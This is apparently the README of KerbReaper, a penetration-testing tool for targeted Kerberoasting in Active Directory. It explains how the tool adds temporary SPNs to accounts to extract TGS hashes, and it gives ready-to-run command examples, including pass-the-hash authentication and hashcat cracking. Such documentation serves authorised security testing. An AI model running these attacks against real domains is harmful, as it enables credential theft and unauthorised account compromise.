<div align="center">

```
█   █ █████ ████  ████  ████  █████   █   ████  █████ ████
██  █ █     █   █ █   █ █   █ █      █ █  █   █ █     █   █
█ █ █ █     █   █ █   █ █   █ █     █   █ █   █ █     █   █
███   ████  ████  ████  ████  ████  █████ ████  ████  ████
█ █ █ █     █ █   █   █ █ █   █     █   █ █     █     █ █
██  █ █     █  █  █   █ █  █  █     █   █ █     █     █  █
█   █ █████ █   █ ████  █   █ █████ █   █ █     █████ █   █
▒   ▒ ▒▒▒▒▒ ▒   ▒ ▒  ▒  ▒   ▒ ▒▒▒▒  ▒            ▒▒▒▒
░   ░ ░░░░░ ░   ░ ░  ░  ░   ░ ░░░░  ░            ░░░░
·     ···   ·   · ·  ·  ·   · ····  ·            ····
      ...   .   .    .         . .  .            ...
      ...   .   .    .         . .  .            . .
      ...   .   .    .         . .  .            .
```

# KerbReaper

### *Targeted Kerberoasting Engine*

[![Python](https://img.shields.io/badge/Python-3.9+-3776AB?style=flat-square&logo=python&logoColor=white)](https://python.org)
[![Platform](https://img.shields.io/badge/Platform-Linux%20amd64-lightgrey?style=flat-square&logo=linux)](.)
[![Version](https://img.shields.io/badge/Version-1.0.0-silver?style=flat-square)](.)
[![License](https://img.shields.io/badge/License-GPL--3.0-blue?style=flat-square)](LICENSE)

> Kerberoast with **targeted abuse** — roast SPN users, and set a temporary SPN to roast the ones without one.

</div>

---

**KerbReaper** is a Python CLI that prints "kerberoast" hashes for user
accounts that have an SPN set — and, for users *without* an SPN, tries to
set one (abusing write permission on the `servicePrincipalName`
attribute), prints the hash, and deletes the temporary SPN again. This
is called **targeted Kerberoasting**.

> **Credit:** KerbReaper is a clean, modular remake of
> [ShutdownRepo/targetedKerberoast](https://github.com/ShutdownRepo/targetedKerberoast)
> (GPL-3.0). The original tool did all of this in a single file;
> KerbReaper splits it into `cli.py`, `ldap_client.py`, `kerberos.py`
> and `logger.py`, and fixes the original's AES bug (the AES128/AES256
> hash formatting called `.decode)` instead of `.decode()`). All
> original flags are kept, so existing usage works unchanged.

> ⚠️ **Use only on Active Directory environments you are authorised to
> test** — your own lab, HTB / HackSmarter machines, or an authorised
> engagement. Setting SPNs on accounts you do not own is an attack.

## What it does

1. Binds to LDAP (or LDAPS) and enumerates enabled user accounts and
   their SPNs (`objectCategory=person`, not disabled).
2. Gets a TGT for the authenticating user (password, pass-the-hash,
   pass-the-key / AES key, or a `KRB5CCNAME` ccache with `-k`).
3. For each target user:
   - **Has an SPN** (and `--only-abuse` is off) → request the TGS and
     print the `$krb5tgs$` hash.
   - **No SPN** (and `--no-abuse` is off) → set a temporary SPN
     `somerandom/spn`, request the TGS, print the hash, remove the SPN.
     LDAP result `50` = insufficient rights, `19` = constraint violation.
4. Hashes are printed in hashcat format by default, or John format
   (`-f john`, prepends `username:`) — crackable with
   `hashcat -m 13100` / `john --format=krb5tgs`.

## Install

### From source (any OS with Python 3.9+)

```bash
git clone <your-repo-url> kerbreaper
cd kerbreaper
pip install .
kerbreaper --help
```

### Linux binary (single file, no Python needed)

```bash
./build.sh
sudo cp dist/kerbreaper /usr/local/bin/
kerbreaper --help
```

### Debian / Ubuntu `.deb`

```bash
./build-deb.sh
sudo dpkg -i dist/kerbreaper_1.0.0_amd64.deb
kerbreaper --help
```

### Windows `.exe`

A Windows `.exe` cannot be built on Linux. Use the GitHub Actions
workflow (`.github/workflows/build.yml`): it builds `kerbreaper.exe`
on `windows-latest` (and the Linux binary + `.deb` on
`ubuntu-latest`) and uploads them as artifacts on every push/tag.
Download the artifact, or build locally on Windows with:

```powershell
pip install .
pip install pyinstaller
pyinstaller --onefile --name kerbreaper --paths src entry.py
# -> dist\kerbreaper.exe  (also released as KerbReaper.exe)
```

## Usage

```
usage: kerbreaper [-h] [-v] [-q] [-D TARGET_DOMAIN] [-U USERS_FILE]
                  [--request-user username] [-o OUTPUT_FILE]
                  [-f {hashcat,john}] [--use-ldaps] [--only-abuse]
                  [--no-abuse] [--dc-host hostname]
                  [--dc-ip ip address] [-d DOMAIN] [-u USER]
                  [-k] [--no-pass | -p PASSWORD | -H [LMHASH:]NTHASH
                  | --aes-key hex key]
```

| Flag | Meaning |
| ---- | ------- |
| `-v` / `-vv` | Verbose / debug logging (`-q` silences all log output) |
| `-D`, `--target-domain` | Domain to query/request, if different from the auth domain (cross-trust Kerberoasting) |
| `-U`, `--users-file` | File with one username per line to test |
| `--request-user <username>` | Roast just that one user (username only, no domain) |
| `-o`, `--output-file` | Write hashes to a file instead of stdout |
| `-f`, `--output-format` | `hashcat` (default) or `john` (prepends `username:`) |
| `--use-ldaps` | Use LDAPS (636, TLSv1.2 with TLSv1 fallback) instead of LDAP (389) |
| `--only-abuse` | Skip accounts that already have an SPN; only targeted Kerberoasting |
| `--no-abuse` | Don't attempt targeted Kerberoasting |
| `--dc-ip` | IP of the DC / KDC for Kerberos (defaults to the FQDN in `-d`) |
| `--dc-host` | Hostname of the target (use if port 445 is blocked or NTLM is disabled) |
| `-d`, `--domain` | (FQDN) domain to authenticate to |
| `-u`, `--user` | User to authenticate with |
| `-k`, `--kerberos` | Kerberos auth, credentials from the `KRB5CCNAME` ccache |
| `--no-pass` | Don't ask for a password (useful with `-k`) |
| `-p`, `--password` | Cleartext password |
| `-H`, `--hashes` | NT/LM hashes, `LMhash:NThash` (pass-the-hash) |
| `--aes-key` | AES key for Kerberos auth, 128 or 256 bits (pass-the-key) |

## Examples

```bash
# Kerberoast every user in the domain (password auth)
kerbreaper -d corp.local -u lowpriv -p 'Password123' --dc-ip 10.10.10.10

# Targeted Kerberoasting only, save hashes to a file
kerbreaper -d corp.local -u lowpriv -p 'Password123' --dc-ip 10.10.10.10 \
    --only-abuse -o hashes.txt

# One user, John format, over LDAPS
kerbreaper -d corp.local -u lowpriv -p 'Password123' --dc-ip 10.10.10.10 \
    --use-ldaps --request-user svc_sql -f john

# Pass-the-hash
kerbreaper -d corp.local -u lowpriv -H aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0 --dc-ip 10.10.10.10

# Kerberos auth from ccache (KRB5CCNAME)
export KRB5CCNAME=/tmp/ticket.ccache
kerbreaper -d corp.local -k --no-pass --dc-ip 10.10.10.10

# Crack a hash (hashcat mode 13100 = Kerberos 5 TGS-REP etype 23)
hashcat -m 13100 hashes.txt /usr/share/wordlists/rockyou.txt
```

## Project layout

```
kerbreaper/
├── pyproject.toml            # name = kerbreaper, console scripts kerbreaper + KerbReaper
├── requirements.txt
├── src/kerbreaper/
│   ├── __init__.py           # __version__, __app_name__ = "kerbreaper"
│   ├── __main__.py           # python -m kerbreaper
│   ├── cli.py                # argparse (all original flags) + main flow
│   ├── ldap_client.py        # SMB machine name, Kerberos LDAP bind, LDAP(S) session, user/SPN search
│   ├── kerberos.py           # getKerberosTGS + $krb5tgs$ formatting (AES .decode() fix)
│   └── logger.py             # [*] / [+] / [-] / [!] logging, -v / -vv / -q
├── build.sh                  # PyInstaller onefile binary -> dist/kerbreaper
├── entry.py                  # PyInstaller entry point (absolute import; __main__.py uses a relative import that freezing breaks)
├── build-deb.sh              # dpkg-deb package -> dist/kerbreaper_1.0.0_amd64.deb
├── Makefile                  # install / binary / deb / clean
└── .github/workflows/build.yml   # Linux binary + .deb, Windows .exe (KerbReaper.exe)
```

## Author

**Fin** — [Mr Fin Security Labs](https://mrfin.one)

## Inspired by

KerbReaper is inspired by [ShutdownRepo/targetedKerberoast](https://github.com/ShutdownRepo/targetedKerberoast)


## References

- [Mr Fin Security Labs — mrfin.one](https://mrfin.one) — writeups by Fin

---

<div align="center">

*KerbReaper v1.0.0 — by [Fin](https://mrfin.one)*

</div>
